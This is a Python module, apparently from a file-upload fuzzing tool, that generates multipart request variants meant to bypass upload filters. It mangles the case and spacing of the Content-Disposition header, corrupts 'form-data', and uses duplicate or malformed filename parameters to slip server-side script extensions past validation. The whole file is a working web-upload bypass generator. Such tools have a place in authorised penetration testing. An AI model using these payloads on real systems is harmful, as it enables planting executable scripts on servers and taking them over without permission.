# -*- coding: utf-8 -*-
"""Content-Disposition 绕过策略"""

from .base import FuzzStrategy
from ..utils.helpers import extract_filename_parts
from ..utils.constants import BACKEND_LANGUAGES


class ContentDispositionStrategy(FuzzStrategy):
    name = "content_disposition"
    description = "Content-Disposition header bypass techniques"
    category = "content_disposition"

    def generate(self, template, filename, extension, content_type):
        _, _, filename_match = extract_filename_parts(template)
        if not filename_match:
            return

        base_name = filename.rsplit('.', 1)[0] if '.' in filename else filename

        for lang in self.config.target_languages:
            ext = BACKEND_LANGUAGES[lang][0]

            cd_variations = [
                ('Content-Disposition', 'content-disposition'),
                ('Content-Disposition', 'CONTENT-DISPOSITION'),
                ('Content-Disposition', 'Content-disposition'),
                ('Content-Disposition', 'ConTENT-DisPoSition'),
                ('Content-Disposition: ', 'Content-Disposition:'),
                ('Content-Disposition: ', 'Content-Disposition:  '),
                ('Content-Disposition: ', 'Content-Disposition:\t'),
            ]

            for old, new in cd_variations:
                if old in template:
                    modified = template.replace(old, new)
                    modified = self._replace_filename(modified, filename_match,
                                                     "{}.{}".format(base_name, ext))
                    yield modified

            fd_variations = [
                ('form-data', 'Form-Data'),
                ('form-data', 'FORM-DATA'),
                ('form-data', 'form-Data'),
                ('form-data', 'form-datA'),
                ('form-data; ', 'form-data;'),
                ('form-data; ', 'form-data;  '),
                ('form-data', '*'),
                ('form-data', 'f+orm-data'),
                ('form-data', 'AAAA="BBBB"'),
                ('form-data; ', ''),
                ('form-data;', 'form-data;;;;;;;;;;'),
                ('form-data;', 'form-datA*;;;;;;;;;;'),
            ]

            for old, new in fd_variations:
                if old in template:
                    modified = template.replace(old, new)
                    modified = self._replace_filename(modified, filename_match,
                                                     "{}.{}".format(base_name, ext))
                    yield modified

            filename_variations = [
                'filename={}.{}'.format(base_name, ext),
                "filename='{}.{}'".format(base_name, ext),
                'filename=`{}.{}`'.format(base_name, ext),
                'filename="{}.{}'.format(base_name, ext),
                "filename='{}.{}".format(base_name, ext),
                'filename="{}.{}\''.format(base_name, ext),
                'filename=="{}.{}"'.format(base_name, ext),
                'filename==="{}.{}"'.format(base_name, ext),
                'filename===="{}.{}"'.format(base_name, ext),
                'filename' + '=' * 50 + '"{}.{}"'.format(base_name, ext),
                'filename="{}.{}"\n'.format(base_name, ext),
                'filename\n="{}.{}"'.format(base_name, ext),
                'filename=\n"{}.{}"'.format(base_name, ext),
                'filename="safe.jpg"; filename="{}.{}"'.format(base_name, ext),
                'filename="{}.{}"; filename="safe.jpg"'.format(base_name, ext),
                'filename="1.jpg";filename="{}.{}"'.format(base_name, ext),
                'filename= ;filename="{}.{}"'.format(base_name, ext),
                'filename="";filename="{}.{}"'.format(base_name, ext),
                'filename="{}\\{}"'.format(base_name, ext),
                'filename;;;;="{}.{}"'.format(base_name, ext),
                'filename;;;;;;;;;;;;;;="{}.{}"'.format(base_name, ext),
                'name="file";;;;;;;;;;;; filename="{}.{}"'.format(base_name, ext),
            ]

            for variation in filename_variations:
                yield template.replace(filename_match, variation)
